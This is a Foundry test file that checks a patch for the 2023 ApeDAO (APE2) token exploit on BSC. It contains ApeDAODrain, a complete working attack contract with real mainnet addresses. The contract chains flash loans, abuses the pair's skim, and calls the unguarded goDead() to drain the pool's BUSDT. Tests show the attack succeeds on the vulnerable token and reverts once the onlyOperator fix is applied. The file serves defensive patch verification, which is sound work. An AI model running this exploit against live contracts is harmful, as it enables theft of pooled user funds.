// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the ApeDAO (APE2) exploit, July 2023 (BSC).
//
// The fix (patch/fix.diff): goDead() gets the contract's existing onlyOperator modifier,
// so only an operator can burn amountToDead out of the APEDAO/BUSDT pair and sync() it.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-07-ApeDAO_exp --match-path test/ApeDAO_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IAPE2 is IERC20Like {
    function goDead() external;
    function amountToDead() external view returns (uint256);
    function operators(address) external view returns (bool);
}

interface IDPPOracleLike {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IPairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function skim(address to) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouterLike {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);

    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;

    function getAmountsOut(uint256 amountIn, address[] memory path) external view returns (uint256[] memory amounts);
}

IERC20Like constant BUSDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IAPE2 constant APEDAO = IAPE2(0xB47955B5B7EAF49C815EBc389850eb576C460092);
IPairLike constant PAIR = IPairLike(0xee2a9D05B943C1F33f3920C750Ac88F74D0220c3);
IRouterLike constant ROUTER = IRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);

/// The DeFiHackLabs attack from test/ApeDAO_exp.sol (same calls, same constants), moved
/// into its own contract so it can run against both versions. It is the same code as the
/// Playground's synthetic exploit `ApeDAODrain`.
contract ApeDAODrain {
    IDPPOracleLike constant DPPOracle1 = IDPPOracleLike(0xFeAFe253802b77456B4627F8c2306a9CeBb5d681);
    IDPPOracleLike constant DPPOracle2 = IDPPOracleLike(0x9ad32e3054268B849b84a8dBcC7c8f7c52E4e69A);
    IDPPOracleLike constant DPPOracle3 = IDPPOracleLike(0x26d0c625e5F5D6de034495fbDe1F6e9377185618);
    IDPPOracleLike constant DPP = IDPPOracleLike(0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476);
    IDPPOracleLike constant DPPAdvanced = IDPPOracleLike(0x81917eb96b397dFb1C6000d28A5bc08c0f05fC1d);

    function run() external {
        DPPOracle1.flashLoan(0, BUSDT.balanceOf(address(DPPOracle1)), address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256 quoteAmount, bytes calldata) external {
        if (msg.sender == address(DPPOracle1)) {
            DPPOracle2.flashLoan(0, BUSDT.balanceOf(address(DPPOracle2)), address(this), new bytes(1));
        } else if (msg.sender == address(DPPOracle2)) {
            DPPAdvanced.flashLoan(0, BUSDT.balanceOf(address(DPPAdvanced)), address(this), new bytes(1));
        } else if (msg.sender == address(DPPAdvanced)) {
            DPPOracle3.flashLoan(0, BUSDT.balanceOf(address(DPPOracle3)), address(this), new bytes(1));
        } else if (msg.sender == address(DPPOracle3)) {
            DPP.flashLoan(0, BUSDT.balanceOf(address(DPP)), address(this), new bytes(1));
        } else {
            BUSDT.approve(address(ROUTER), type(uint256).max);
            address[] memory path = new address[](2);
            path[0] = address(BUSDT);
            path[1] = address(APEDAO);
            ROUTER.swapExactTokensForTokens(19_000 * 1e18, 0, path, address(this), block.timestamp + 100);
            for (uint256 i; i < 16; i++) {
                APEDAO.transfer(address(PAIR), APEDAO.balanceOf(address(this)));
                PAIR.skim(address(this));
            }
            APEDAO.goDead();

            BUSDT.transfer(address(PAIR), 1001);
            uint256 amountIn = APEDAO.balanceOf(address(this));
            APEDAO.transfer(address(PAIR), APEDAO.balanceOf(address(this)));
            path[0] = address(APEDAO);
            path[1] = address(BUSDT);
            uint256[] memory amounts = ROUTER.getAmountsOut(amountIn, path);
            PAIR.swap(amounts[1], 0, address(this), bytes(""));
        }
        BUSDT.transfer(msg.sender, quoteAmount);
    }
}

contract ApeDAOPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xb47955b5b7eaf49c815ebc389850eb576c460092.hex";
    // APE2 storage: Ownable._owner (0), _balances (1), _allowances (2), _totalSupply (3),
    // _name (4), _symbol (5), _paused (6), operators (7), USDT (8), ...
    uint256 constant OPERATORS_SLOT = 7;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 30_072_293);
        vm.label(address(BUSDT), "BUSDT");
        vm.label(address(APEDAO), "APEDAO");
        vm.label(address(PAIR), "Pair");
        vm.label(address(ROUTER), "Router");
    }

    function _applyPatch() internal {
        vm.etch(address(APEDAO), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched token lets the attack drain the pair's BUSDT.
    function test_vulnerable_drainsPairBUSDT() public {
        uint256 pairBefore = BUSDT.balanceOf(address(PAIR));
        ApeDAODrain drain = new ApeDAODrain();
        drain.run();
        uint256 profit = BUSDT.balanceOf(address(drain));
        emit log_named_decimal_uint("vulnerable: attacker BUSDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair BUSDT before", pairBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair BUSDT after", BUSDT.balanceOf(address(PAIR)), 18);
        assertGt(profit, 7_000 ether, "vulnerable APE2: attacker profits");
    }

    /// The patched token: the same attack reverts at goDead() and the pair keeps its BUSDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairBusdtBefore = BUSDT.balanceOf(address(PAIR));
        uint256 pairApeBefore = APEDAO.balanceOf(address(PAIR));
        ApeDAODrain drain = new ApeDAODrain();

        vm.expectRevert(bytes("Operator: caller is not the operator"));
        drain.run();

        emit log_named_decimal_uint("patched: attacker BUSDT", BUSDT.balanceOf(address(drain)), 18);
        emit log_named_decimal_uint("patched: pair BUSDT", BUSDT.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("patched: pair APEDAO", APEDAO.balanceOf(address(PAIR)), 18);
        assertEq(BUSDT.balanceOf(address(drain)), 0, "attacker gets no BUSDT");
        assertEq(BUSDT.balanceOf(address(PAIR)), pairBusdtBefore, "pair keeps its BUSDT");
        assertEq(APEDAO.balanceOf(address(PAIR)), pairApeBefore, "no APEDAO burned from the pair");
    }

    /// Honest trading still works on the patched token: a buy and a taxed sell through the
    /// router, and the sell still accrues amountToDead.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(address(BUSDT), user, 100 ether);

        vm.startPrank(user);
        BUSDT.approve(address(ROUTER), type(uint256).max);
        APEDAO.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(BUSDT);
        path[1] = address(APEDAO);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(100 ether, 0, path, user, block.timestamp);
        uint256 bought = APEDAO.balanceOf(user);
        assertGt(bought, 0, "buy delivers APEDAO");

        uint256 toDeadBefore = APEDAO.amountToDead();
        path[0] = address(APEDAO);
        path[1] = address(BUSDT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(bought, 0, path, user, block.timestamp);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: APEDAO bought for 100 BUSDT", bought, 18);
        emit log_named_decimal_uint("patched: BUSDT back after selling it", BUSDT.balanceOf(user), 18);
        assertEq(APEDAO.balanceOf(user), 0, "sell takes the whole bag");
        assertGt(BUSDT.balanceOf(user), 0, "sell pays BUSDT");
        assertEq(APEDAO.amountToDead(), toDeadBefore + bought * 20 / 100, "sell accrues 20% to amountToDead");
    }

    /// The burn itself still works for an operator; an outsider is refused.
    function test_patched_operatorCanStillGoDead() public {
        _applyPatch();
        // A real sell so amountToDead holds a known, honest amount.
        address user = makeAddr("user");
        deal(address(BUSDT), user, 100 ether);
        vm.startPrank(user);
        BUSDT.approve(address(ROUTER), type(uint256).max);
        APEDAO.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(BUSDT);
        path[1] = address(APEDAO);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(100 ether, 0, path, user, block.timestamp);
        path[0] = address(APEDAO);
        path[1] = address(BUSDT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            APEDAO.balanceOf(user), 0, path, user, block.timestamp
        );
        vm.stopPrank();

        uint256 toDead = APEDAO.amountToDead();
        assertGt(toDead, 0, "amountToDead accrued");

        address outsider = makeAddr("outsider");
        vm.prank(outsider);
        vm.expectRevert(bytes("Operator: caller is not the operator"));
        APEDAO.goDead();

        // The team's keeper is an operator (the fork dump does not hold the owner slot, so
        // the operators entry is written directly; setOperator() would write the same slot).
        address keeper = makeAddr("keeper");
        vm.store(address(APEDAO), keccak256(abi.encode(keeper, OPERATORS_SLOT)), bytes32(uint256(1)));
        assertTrue(APEDAO.operators(keeper), "keeper is an operator");

        uint256 pairApeBefore = APEDAO.balanceOf(address(PAIR));
        uint256 deadBefore = APEDAO.balanceOf(address(0xdEaD));
        vm.prank(keeper);
        APEDAO.goDead();

        (, uint112 reserveApe,) = PAIR.getReserves(); // token0 = BUSDT, token1 = APEDAO
        emit log_named_decimal_uint("patched: keeper's goDead() burned from the pair", toDead, 18);
        assertEq(APEDAO.amountToDead(), 0, "counter reset");
        assertEq(APEDAO.balanceOf(address(PAIR)), pairApeBefore - toDead, "burned from the pair");
        assertEq(APEDAO.balanceOf(address(0xdEaD)), deadBefore + toDead, "sent to 0xdEaD");
        assertEq(uint256(reserveApe), APEDAO.balanceOf(address(PAIR)), "pair synced");
    }
}
